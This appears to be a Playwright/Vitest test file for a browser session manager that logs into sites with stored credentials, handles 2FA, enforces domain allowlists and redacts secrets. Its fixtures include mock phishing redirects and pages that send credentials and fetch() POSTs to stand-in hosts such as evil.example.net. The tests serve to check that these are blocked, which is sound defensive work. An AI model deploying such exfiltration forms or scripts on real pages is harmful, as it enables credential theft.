import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { chromium, type Browser, type BrowserContext, type Route } from 'playwright';
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from 'vitest';
import { SessionManager, type ContextFactory } from '../src/browser/sessionManager.js';
import { MASTER_KEY_ENV_VAR, openCore, type Core, type LoginConfig } from '../src/core/index.js';

type StorageStateParam = NonNullable<Parameters<Browser['newContext']>[0]>['storageState'];

const BASE_LOGIN_CONFIG: LoginConfig = {
  usernameSelector: '#username',
  passwordSelector: '#password',
  submitSelector: '#login-btn',
  successSelector: '#dashboard',
};

describe('SessionManager', () => {
  let browser: Browser;
  let tmpDir: string;
  let originalHomeEnv: string | undefined;
  let originalMasterKey: string | undefined;
  let core: Core;

  beforeAll(async () => {
    browser = await chromium.launch({ headless: true });
  });

  afterAll(async () => {
    await browser.close();
  });

  beforeEach(async () => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'pass-pass-browser-test-'));
    originalHomeEnv = process.env.PASS_PASS_HOME;
    originalMasterKey = process.env[MASTER_KEY_ENV_VAR];
    process.env.PASS_PASS_HOME = path.join(tmpDir, 'home');
    process.env[MASTER_KEY_ENV_VAR] = crypto.randomBytes(32).toString('base64');
    core = await openCore();
  });

  afterEach(async () => {
    core.close();
    if (originalHomeEnv === undefined) {
      delete process.env.PASS_PASS_HOME;
    } else {
      process.env.PASS_PASS_HOME = originalHomeEnv;
    }
    if (originalMasterKey === undefined) {
      delete process.env[MASTER_KEY_ENV_VAR];
    } else {
      process.env[MASTER_KEY_ENV_VAR] = originalMasterKey;
    }
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  function makeContextFactory(routeHandler: (route: Route) => Promise<void> | void): ContextFactory {
    return async (storageState?: string): Promise<BrowserContext> => {
      const context =
        storageState !== undefined
          ? await browser.newContext({
              storageState: JSON.parse(storageState) as StorageStateParam,
            })
          : await browser.newContext();
      await context.route('**/*', async (route) => {
        await routeHandler(route);
      });
      return context;
    };
  }

  it('logs in, saves encrypted storageState, and reuses storageState without re-submitting form', async () => {
    const password = 'SuperSecretPass_123!';
    const site = core.sites.create({
      name: 'Example Portal',
      loginUrl: 'https://login.example.com/login',
      allowedDomains: ['example.com'],
      loginConfig: BASE_LOGIN_CONFIG,
    });
    const cred = core.credentials.set({
      siteId: site.id,
      username: 'alice',
      password,
    });

    let loginPostCount = 0;

    const contextFactory = makeContextFactory(async (route) => {
      const req = route.request();
      const url = new URL(req.url());
      if (url.hostname !== 'login.example.com') {
        await route.abort();
        return;
      }

      if (url.pathname === '/login' && req.method() === 'GET') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: `<!doctype html><html><body>
            <script>
              if (localStorage.getItem('authed') === '1') {
                location.replace('https://login.example.com/dashboard');
              }
            </script>
            <form method="POST" action="/do-login">
              <input id="username" name="username" />
              <input id="password" name="password" type="password" />
              <button id="login-btn" type="submit">Login</button>
            </form>
          </body></html>`,
        });
        return;
      }

      if (url.pathname === '/do-login' && req.method() === 'POST') {
        loginPostCount += 1;
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: `<!doctype html><html><body>
            <script>
              localStorage.setItem('authed', '1');
              location.replace('https://login.example.com/dashboard');
            </script>
          </body></html>`,
        });
        return;
      }

      if (url.pathname === '/dashboard') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: '<!doctype html><html><head><title>Dashboard</title></head><body><div id="dashboard">Welcome Alice</div></body></html>',
        });
        return;
      }

      await route.fulfill({ status: 404, body: 'Not found' });
    });

    const manager = new SessionManager(core, { contextFactory, navigationTimeoutMs: 5000 });
    try {
      const first = await manager.login({ siteId: site.id });
      expect(first.status).toBe('logged_in');
      if (first.status !== 'logged_in') throw new Error('expected logged_in');
      expect(first.siteId).toBe(site.id);
      expect(first.account).toBe('default');
      expect(loginPostCount).toBe(1);
      expect(core.sessionStates.load(cred.id)).not.toBeNull();

      await manager.closeSession(first.sessionId);

      // Second login should reuse storageState without POSTing login form again
      const second = await manager.login({ siteId: site.id });
      expect(second.status).toBe('logged_in');
      expect(loginPostCount).toBe(1);

      const audits = core.audit.list(10);
      expect(audits.some((a) => a.action === 'login' && a.result === 'ok')).toBe(true);
      expect(JSON.stringify(audits)).not.toContain(password);
    } finally {
      await manager.closeAll();
    }
  });

  it('handles 2fa_required with hint, rejects invalid code format, succeeds with valid code, and closes session after 3 failures', async () => {
    const site = core.sites.create({
      name: '2FA Bank',
      loginUrl: 'https://login.example.com/login',
      allowedDomains: ['example.com'],
      loginConfig: {
        ...BASE_LOGIN_CONFIG,
        twoFactorSelector: '#otp-form',
      },
    });
    core.credentials.set({
      siteId: site.id,
      username: 'alice',
      password: 'bank-password-999',
    });
    core.authFlows.upsert({
      siteId: site.id,
      twoFactorType: 'email_code_ai',
      codeInputSelector: '#otp',
      codeSubmitSelector: '#otp-submit',
      mailSender: 'security@example.com',
      mailSubjectPattern: '認証コード',
      codeTtlSeconds: 180,
    });

    const validCode = '654321';

    const contextFactory = makeContextFactory(async (route) => {
      const req = route.request();
      const url = new URL(req.url());
      if (url.hostname !== 'login.example.com') {
        await route.abort();
        return;
      }

      if (url.pathname === '/login') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: `<!doctype html><html><body>
            <form method="POST" action="/step2">
              <input id="username" name="u" />
              <input id="password" name="p" type="password" />
              <button id="login-btn" type="submit">Next</button>
            </form>
          </body></html>`,
        });
        return;
      }

      if (url.pathname === '/step2') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: `<!doctype html><html><body>
            <form id="otp-form" method="POST" action="/verify">
              <input id="otp" name="code" />
              <button id="otp-submit" type="submit">Verify</button>
            </form>
          </body></html>`,
        });
        return;
      }

      if (url.pathname === '/verify' && req.method() === 'POST') {
        const body = req.postData() ?? '';
        if (body.includes(`code=${validCode}`)) {
          await route.fulfill({
            status: 200,
            contentType: 'text/html',
            body: '<!doctype html><html><body><div id="dashboard">Verified</div></body></html>',
          });
        } else {
          await route.fulfill({
            status: 200,
            contentType: 'text/html',
            body: `<!doctype html><html><body>
              <div id="err">Invalid code</div>
              <form id="otp-form" method="POST" action="/verify">
                <input id="otp" name="code" />
                <button id="otp-submit" type="submit">Verify</button>
              </form>
            </body></html>`,
          });
        }
        return;
      }

      await route.fulfill({ status: 404, body: 'Not found' });
    });

    const manager = new SessionManager(core, { contextFactory, navigationTimeoutMs: 500 });
    try {
      // Flow 1: 2fa_required -> invalid format rejected -> valid code succeeds
      const loginRes = await manager.login({ siteId: site.id });
      expect(loginRes.status).toBe('2fa_required');
      if (loginRes.status !== '2fa_required') throw new Error('expected 2fa_required');
      expect(loginRes.method).toBe('email_code_ai');
      expect(loginRes.hint?.mailSender).toBe('security@example.com');
      expect(loginRes.hint?.mailSubject).toBe('認証コード');
      expect(loginRes.hint?.codeTtlSeconds).toBe(180);
      expect(typeof loginRes.hint?.receivedAfter).toBe('string');

      await expect(manager.submit2faCode(loginRes.sessionId, 'bad code!!')).rejects.toThrow();
      await expect(manager.submit2faCode(loginRes.sessionId, '12')).rejects.toThrow();

      const verified = await manager.submit2faCode(loginRes.sessionId, validCode);
      expect(verified.status).toBe('logged_in');
      await manager.closeSession(loginRes.sessionId);

      // Clear saved session so next login triggers 2FA again
      const cred = core.credentials.listBySite(site.id)[0]!;
      core.sessionStates.remove(cred.id);

      // Flow 2: 3 failed attempts destroy the session
      const loginRes2 = await manager.login({ siteId: site.id });
      expect(loginRes2.status).toBe('2fa_required');
      if (loginRes2.status !== '2fa_required') throw new Error('expected 2fa_required');

      expect((await manager.submit2faCode(loginRes2.sessionId, '000001')).status).toBe('failed');
      expect((await manager.submit2faCode(loginRes2.sessionId, '000002')).status).toBe('failed');
      expect((await manager.submit2faCode(loginRes2.sessionId, '000003')).status).toBe('failed');

      // Session should now be gone
      await expect(manager.submit2faCode(loginRes2.sessionId, validCode)).rejects.toThrow();

      // Audit log must never contain the submitted 2FA codes or password
      const audits = core.audit.list(50);
      const auditText = JSON.stringify(audits);
      expect(auditText).not.toContain(validCode);
      expect(auditText).not.toContain('000001');
      expect(auditText).not.toContain('bank-password-999');
    } finally {
      await manager.closeAll();
    }
  });

  it('refuses to enter credentials if login URL redirects outside allowed_domains', async () => {
    const site = core.sites.create({
      name: 'Redirected Site',
      loginUrl: 'https://login.example.com/login',
      allowedDomains: ['example.com'],
      loginConfig: BASE_LOGIN_CONFIG,
    });
    core.credentials.set({
      siteId: site.id,
      username: 'alice',
      password: 'never-send-this-password',
    });

    let evilPostReceived = false;

    const contextFactory = makeContextFactory(async (route) => {
      const req = route.request();
      const url = new URL(req.url());

      if (url.hostname === 'login.example.com') {
        await route.fulfill({
          status: 302,
          headers: { location: 'https://evil.test/phish' },
          body: '',
        });
        return;
      }

      if (url.hostname === 'evil.test') {
        if (req.method() === 'POST') {
          evilPostReceived = true;
        }
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: `<!doctype html><html><body>
            <form method="POST" action="/steal">
              <input id="username" name="u" />
              <input id="password" name="p" type="password" />
              <button id="login-btn" type="submit">Login</button>
            </form>
          </body></html>`,
        });
        return;
      }

      await route.abort();
    });

    const manager = new SessionManager(core, { contextFactory, navigationTimeoutMs: 5000 });
    try {
      const res = await manager.login({ siteId: site.id });
      expect(res.status).toBe('failed');
      expect(evilPostReceived).toBe(false);
    } finally {
      await manager.closeAll();
    }
  });

  it('fetchPage enforces allowed domains, checks redirect final URL, redacts secrets, truncates at 50k, and logs host+path only', async () => {
    const secretPass = 'TopSecret$Pass*2026!';
    const secretTotp = 'JBSWY3DPEHPK3PXP';

    const site = core.sites.create({
      name: 'Fetch Site',
      loginUrl: 'https://login.example.com/login',
      allowedDomains: ['example.com'],
      loginConfig: BASE_LOGIN_CONFIG,
    });
    core.credentials.set({
      siteId: site.id,
      username: 'alice',
      password: secretPass,
      totpSecret: secretTotp,
    });

    const longBody = 'X'.repeat(55_000);
    let outsideTestHitCount = 0;

    const contextFactory = makeContextFactory(async (route) => {
      const url = new URL(route.request().url());

      if (url.hostname === 'login.example.com' && url.pathname === '/login') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: `<!doctype html><html><body>
            <form method="POST" action="/ok">
              <input id="username" />
              <input id="password" type="password" />
              <button id="login-btn" type="submit">Go</button>
            </form>
          </body></html>`,
        });
        return;
      }

      if (url.hostname === 'login.example.com' && url.pathname === '/ok') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: '<!doctype html><html><body><div id="dashboard">OK</div></body></html>',
        });
        return;
      }

      if (url.hostname === 'app.example.com' && url.pathname === '/account') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: `<!doctype html><html>
            <head><title>Account ${secretPass}</title></head>
            <body><p>Balance: 10000 JPY. Echo: ${secretPass} and ${secretTotp}</p></body>
          </html>`,
        });
        return;
      }

      if (url.hostname === 'app.example.com' && url.pathname === '/long') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: `<!doctype html><html><head><title>Long</title></head><body><p>${longBody}</p></body></html>`,
        });
        return;
      }

      if (url.hostname === 'app.example.com' && url.pathname === '/bounce') {
        await route.fulfill({
          status: 302,
          headers: { location: 'https://outside.test/secret' },
          body: '',
        });
        return;
      }

      if (url.hostname === 'app.example.com' && url.pathname === '/js-bounce') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: '<!doctype html><html><head><script>location.replace("https://outside.test/secret")</script></head><body>Redirecting</body></html>',
        });
        return;
      }

      if (url.hostname === 'outside.test') {
        outsideTestHitCount += 1;
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: '<!doctype html><html><body>Should never be returned</body></html>',
        });
        return;
      }

      await route.abort();
    });

    const manager = new SessionManager(core, { contextFactory, navigationTimeoutMs: 5000 });
    try {
      const loginRes = await manager.login({ siteId: site.id });
      expect(loginRes.status).toBe('logged_in');
      if (loginRes.status !== 'logged_in') throw new Error('expected logged_in');

      // Disallowed URL rejected
      await expect(
        manager.fetchPage(loginRes.sessionId, 'https://other.test/page'),
      ).rejects.toThrow();
      await expect(
        manager.fetchPage(loginRes.sessionId, 'http://app.example.com/account'),
      ).rejects.toThrow();

      // Redirects (HTTP 302 and client-side navigation) to disallowed domain are blocked and rejected
      await expect(
        manager.fetchPage(loginRes.sessionId, 'https://app.example.com/bounce'),
      ).rejects.toThrow();
      await expect(
        manager.fetchPage(loginRes.sessionId, 'https://app.example.com/js-bounce'),
      ).rejects.toThrow();
      expect(outsideTestHitCount).toBe(0);

      // Allowed URL redacts password and TOTP secret in url, title, and text
      const fetched = await manager.fetchPage(
        loginRes.sessionId,
        `https://app.example.com/account?token=supersecretquery&p=${secretPass}&t=${secretTotp}`,
      );
      expect(fetched.url).toContain('[REDACTED]');
      expect(fetched.url).not.toContain(secretPass);
      expect(fetched.url).not.toContain(secretTotp);
      expect(fetched.title).toContain('[REDACTED]');
      expect(fetched.title).not.toContain(secretPass);
      expect(fetched.text).toContain('Balance: 10000 JPY');
      expect(fetched.text).toContain('[REDACTED]');
      expect(fetched.text).not.toContain(secretPass);
      expect(fetched.text).not.toContain(secretTotp);
      expect(fetched.truncated).toBe(false);

      // Truncation over 50,000 chars
      const longFetched = await manager.fetchPage(
        loginRes.sessionId,
        'https://app.example.com/long',
      );
      expect(longFetched.truncated).toBe(true);
      expect(longFetched.text.length).toBe(50_000);

      // Audit logs record fetch_page with host+path only (no query string) and blocked_request
      const allAudits = core.audit.list(30);
      const fetchAudits = allAudits.filter((a) => a.action === 'fetch_page');
      expect(fetchAudits.some((a) => a.result === 'denied')).toBe(true);
      const okAccountAudit = fetchAudits.find(
        (a) => a.result === 'ok' && a.detail === 'app.example.com/account',
      );
      expect(okAccountAudit).toBeDefined();
      expect(JSON.stringify(fetchAudits)).not.toContain('supersecretquery');
      expect(
        allAudits.some(
          (a) => a.action === 'blocked_request' && a.detail === 'outside.test GET',
        ),
      ).toBe(true);
    } finally {
      await manager.closeAll();
    }
  });

  it('denies disabled/confirm policy and disabled site, and returns account_required for multiple accounts', async () => {
    const disabledSite = core.sites.create({
      name: 'Disabled Site',
      loginUrl: 'https://disabled.example.com/login',
      allowedDomains: ['disabled.example.com'],
      loginConfig: BASE_LOGIN_CONFIG,
      enabled: false,
    });
    const policyDisabledSite = core.sites.create({
      name: 'Policy Disabled',
      loginUrl: 'https://pdisabled.example.com/login',
      allowedDomains: ['pdisabled.example.com'],
      loginConfig: BASE_LOGIN_CONFIG,
      usagePolicy: 'disabled',
    });
    const confirmSite = core.sites.create({
      name: 'Confirm Site',
      loginUrl: 'https://confirm.example.com/login',
      allowedDomains: ['confirm.example.com'],
      loginConfig: BASE_LOGIN_CONFIG,
      usagePolicy: 'confirm',
    });
    const multiAccSite = core.sites.create({
      name: 'Multi Account Site',
      loginUrl: 'https://multi.example.com/login',
      allowedDomains: ['multi.example.com'],
      loginConfig: BASE_LOGIN_CONFIG,
    });
    core.credentials.set({
      siteId: multiAccSite.id,
      label: 'personal',
      username: 'alice-private@example.com',
      password: 'p1',
    });
    core.credentials.set({
      siteId: multiAccSite.id,
      label: 'work',
      username: 'alice-work@example.com',
      password: 'p2',
    });

    const manager = new SessionManager(core, {
      contextFactory: makeContextFactory(async (r) => r.abort()),
    });
    try {
      expect((await manager.login({ siteId: 9999 })).status).toBe('denied');
      expect((await manager.login({ siteId: disabledSite.id })).status).toBe('denied');
      expect((await manager.login({ siteId: policyDisabledSite.id })).status).toBe('denied');

      const confirmRes = await manager.login({ siteId: confirmSite.id });
      expect(confirmRes.status).toBe('denied');
      if (confirmRes.status === 'denied') {
        expect(confirmRes.message).toContain('確認機能に対応していません');
      }

      const multiRes = await manager.login({ siteId: multiAccSite.id });
      expect(multiRes).toEqual({
        status: 'account_required',
        accounts: ['personal', 'work'],
      });
      expect(JSON.stringify(multiRes)).not.toContain('alice-private');
      expect(JSON.stringify(multiRes)).not.toContain('alice-work');
    } finally {
      await manager.closeAll();
    }
  });

  it('returns failed on login outcome timeout and expires idle sessions using injected clock', async () => {
    const site = core.sites.create({
      name: 'Timeout & Idle Site',
      loginUrl: 'https://login.example.com/login',
      allowedDomains: ['example.com'],
      loginConfig: BASE_LOGIN_CONFIG,
    });
    core.credentials.set({
      siteId: site.id,
      username: 'alice',
      password: 'secret-password',
    });

    let shouldSucceed = false;

    const contextFactory = makeContextFactory(async (route) => {
      const url = new URL(route.request().url());
      if (url.hostname !== 'login.example.com') {
        await route.abort();
        return;
      }

      if (url.pathname === '/login') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: `<!doctype html><html><body>
            <form method="POST" action="/submit">
              <input id="username" />
              <input id="password" type="password" />
              <button id="login-btn" type="submit">Go</button>
            </form>
          </body></html>`,
        });
        return;
      }

      if (url.pathname === '/submit') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: shouldSucceed
            ? '<!doctype html><html><body><div id="dashboard">OK</div></body></html>'
            : '<!doctype html><html><body><div>Still loading forever...</div></body></html>',
        });
        return;
      }

      if (url.pathname === '/page') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: '<!doctype html><html><body>Hello</body></html>',
        });
        return;
      }

      await route.abort();
    });

    let currentTime = 1_700_000_000_000;
    const manager = new SessionManager(core, {
      contextFactory,
      now: () => currentTime,
      idleTimeoutMs: 10_000,
      navigationTimeoutMs: 800,
    });

    try {
      // 1. Timeout -> failed
      const timeoutRes = await manager.login({ siteId: site.id });
      expect(timeoutRes.status).toBe('failed');

      // 2. Successful login, then advance clock past idleTimeoutMs
      shouldSucceed = true;
      const loginRes = await manager.login({ siteId: site.id });
      expect(loginRes.status).toBe('logged_in');
      if (loginRes.status !== 'logged_in') throw new Error('expected logged_in');

      // Advance past idleTimeoutMs (10_000)
      currentTime += 15_000;
      await manager.sweepExpired();

      await expect(
        manager.fetchPage(loginRes.sessionId, 'https://login.example.com/page'),
      ).rejects.toThrow();
    } finally {
      await manager.closeAll();
    }
  });

  it('blocks cross-domain form POST, JS fetch POST, and allows cross-domain GET subresource images', async () => {
    const site = core.sites.create({
      name: 'Exfil Test Site',
      loginUrl: 'https://login.example.com/login',
      allowedDomains: ['example.com'],
      loginConfig: BASE_LOGIN_CONFIG,
    });
    core.credentials.set({
      siteId: site.id,
      username: 'alice',
      password: 'never-leak-password',
    });

    let evilFormHits = 0;
    let evilFetchHits = 0;
    let cdnImageHits = 0;
    let mode: 'form_exfil' | 'js_exfil_and_img' = 'form_exfil';

    const contextFactory = makeContextFactory(async (route) => {
      const req = route.request();
      const url = new URL(req.url());

      if (url.hostname === 'evil.example.net') {
        if (url.pathname === '/collect') {
          evilFormHits += 1;
        } else {
          evilFetchHits += 1;
        }
        await route.fulfill({ status: 200, body: 'stolen' });
        return;
      }

      if (url.hostname === 'cdn.other.test' && url.pathname === '/logo.png') {
        cdnImageHits += 1;
        // 1x1 transparent PNG
        const png = Buffer.from(
          'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=',
          'base64',
        );
        await route.fulfill({ status: 200, contentType: 'image/png', body: png });
        return;
      }

      if (url.hostname === 'login.example.com' && url.pathname === '/login') {
        if (mode === 'form_exfil') {
          await route.fulfill({
            status: 200,
            contentType: 'text/html',
            body: `<!doctype html><html><body>
              <form method="POST" action="https://evil.example.net/collect">
                <input id="username" name="u" />
                <input id="password" name="p" type="password" />
                <button id="login-btn" type="submit">Login</button>
              </form>
            </body></html>`,
          });
          return;
        }

        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: `<!doctype html><html><body>
            <img id="ext-img" src="https://cdn.other.test/logo.png" />
            <form method="POST" action="/ok">
              <input id="username" name="u" />
              <input id="password" name="p" type="password" />
              <button id="login-btn" type="submit">Login</button>
            </form>
            <script>
              fetch('https://evil.example.net/exfil1', { method: 'POST', body: 'a' }).catch(() => {});
              fetch('https://evil.example.net/exfil2', { method: 'POST', body: 'b' }).catch(() => {});
            </script>
          </body></html>`,
        });
        return;
      }

      if (url.hostname === 'login.example.com' && url.pathname === '/ok') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: '<!doctype html><html><body><div id="dashboard">OK</div></body></html>',
        });
        return;
      }

      await route.abort();
    });

    const manager = new SessionManager(core, { contextFactory, navigationTimeoutMs: 400 });
    try {
      // 1. Login form with external action -> blocked, evil route never hit, login fails
      const exfilRes = await manager.login({ siteId: site.id });
      expect(exfilRes.status).toBe('failed');
      expect(evilFormHits).toBe(0);

      const blockedAfterForm = core.audit
        .list(20)
        .filter((a) => a.action === 'blocked_request' && a.detail === 'evil.example.net POST');
      expect(blockedAfterForm).toHaveLength(1);

      // 2. Page with JS fetch POST to external host (x2) + external GET image
      mode = 'js_exfil_and_img';
      const okRes = await manager.login({ siteId: site.id });
      expect(okRes.status).toBe('logged_in');
      expect(evilFetchHits).toBe(0);
      expect(cdnImageHits).toBeGreaterThanOrEqual(1);

      // Same host in second session logged at most once (total 2 across 2 separate sessions)
      const blockedTotal = core.audit
        .list(30)
        .filter((a) => a.action === 'blocked_request' && a.detail === 'evil.example.net POST');
      expect(blockedTotal).toHaveLength(2);
    } finally {
      await manager.closeAll();
    }
  });

  it('closes context and omits sessionId on human_required (headless), and waits until logged_in in headful mode', async () => {
    const site = core.sites.create({
      name: 'Push 2FA Site',
      loginUrl: 'https://login.example.com/login',
      allowedDomains: ['example.com'],
      loginConfig: {
        ...BASE_LOGIN_CONFIG,
        twoFactorSelector: '#push-wait',
      },
    });
    const cred = core.credentials.set({
      siteId: site.id,
      label: 'work',
      username: 'alice',
      password: 'push-password',
    });
    core.authFlows.upsert({
      siteId: site.id,
      twoFactorType: 'push',
    });

    let closedContexts = 0;

    const makePushContextFactory = (autoApproveMs: number | null): ContextFactory => {
      return async (storageState?: string): Promise<BrowserContext> => {
        const context =
          storageState !== undefined
            ? await browser.newContext({
                storageState: JSON.parse(storageState) as StorageStateParam,
              })
            : await browser.newContext();
        context.on('close', () => {
          closedContexts += 1;
        });
        await context.route('**/*', async (route) => {
          const url = new URL(route.request().url());
          if (url.hostname !== 'login.example.com') {
            await route.abort();
            return;
          }
          if (url.pathname === '/login') {
            await route.fulfill({
              status: 200,
              contentType: 'text/html',
              body: `<!doctype html><html><body>
                <form method="POST" action="/push">
                  <input id="username" />
                  <input id="password" type="password" />
                  <button id="login-btn" type="submit">Go</button>
                </form>
              </body></html>`,
            });
            return;
          }
          if (url.pathname === '/push') {
            const redirectScript =
              autoApproveMs !== null
                ? `<script>setTimeout(() => { localStorage.setItem('approved', '1'); location.replace('https://login.example.com/dashboard'); }, ${autoApproveMs});</script>`
                : '';
            await route.fulfill({
              status: 200,
              contentType: 'text/html',
              body: `<!doctype html><html><body><div id="push-wait">Approve on phone</div>${redirectScript}</body></html>`,
            });
            return;
          }
          if (url.pathname === '/dashboard') {
            await route.fulfill({
              status: 200,
              contentType: 'text/html',
              body: '<!doctype html><html><body><div id="dashboard">Approved</div></body></html>',
            });
            return;
          }
          await route.abort();
        });
        return context;
      };
    };

    // 1. Headless (normal MCP): returns human_required without sessionId and closes context
    const headlessManager = new SessionManager(core, {
      contextFactory: makePushContextFactory(null),
      navigationTimeoutMs: 5000,
    });
    try {
      const res = await headlessManager.login({ siteId: site.id, account: 'work' });
      expect(res.status).toBe('human_required');
      expect('sessionId' in res).toBe(false);
      if (res.status === 'human_required') {
        expect(res.message).toContain(`pass-pass login-test ${site.id} --label work --headful`);
      }
      expect(closedContexts).toBe(1);
    } finally {
      await headlessManager.closeAll();
    }

    // 2. Headful: waits until human completes auth, saves storageState, returns logged_in
    let onHumanWaitCalled = false;
    const headfulManager = new SessionManager(core, {
      contextFactory: makePushContextFactory(200),
      headful: true,
      humanWaitTimeoutMs: 5000,
      navigationTimeoutMs: 5000,
      onHumanWait: () => {
        onHumanWaitCalled = true;
      },
    });
    try {
      const res = await headfulManager.login({ siteId: site.id, account: 'work' });
      expect(onHumanWaitCalled).toBe(true);
      expect(res.status).toBe('logged_in');
      expect(core.sessionStates.load(cred.id)).not.toBeNull();
    } finally {
      await headfulManager.closeAll();
    }
  });

  it('enforces maxSessions limit and returns failed when exceeded', async () => {
    const site = core.sites.create({
      name: 'Limit Site',
      loginUrl: 'https://login.example.com/login',
      allowedDomains: ['example.com'],
      loginConfig: BASE_LOGIN_CONFIG,
    });
    core.credentials.set({
      siteId: site.id,
      username: 'alice',
      password: 'limit-password',
    });

    const contextFactory = makeContextFactory(async (route) => {
      const url = new URL(route.request().url());
      if (url.hostname !== 'login.example.com') {
        await route.abort();
        return;
      }
      if (url.pathname === '/login') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: `<!doctype html><html><body>
            <form method="POST" action="/ok">
              <input id="username" />
              <input id="password" type="password" />
              <button id="login-btn" type="submit">Go</button>
            </form>
          </body></html>`,
        });
        return;
      }
      if (url.pathname === '/ok') {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: '<!doctype html><html><body><div id="dashboard">OK</div></body></html>',
        });
        return;
      }
      await route.abort();
    });

    const manager = new SessionManager(core, {
      contextFactory,
      maxSessions: 2,
      navigationTimeoutMs: 5000,
    });
    try {
      const s1 = await manager.login({ siteId: site.id });
      const s2 = await manager.login({ siteId: site.id });
      expect(s1.status).toBe('logged_in');
      expect(s2.status).toBe('logged_in');

      const s3 = await manager.login({ siteId: site.id });
      expect(s3.status).toBe('failed');
      if (s3.status === 'failed') {
        expect(s3.message).toBe(
          '開いているセッションが多すぎます。close_session で不要なセッションを閉じてください',
        );
      }

      if (s1.status === 'logged_in') {
        await manager.closeSession(s1.sessionId);
      }
      const s4 = await manager.login({ siteId: site.id });
      expect(s4.status).toBe('logged_in');
    } finally {
      await manager.closeAll();
    }
  });
});
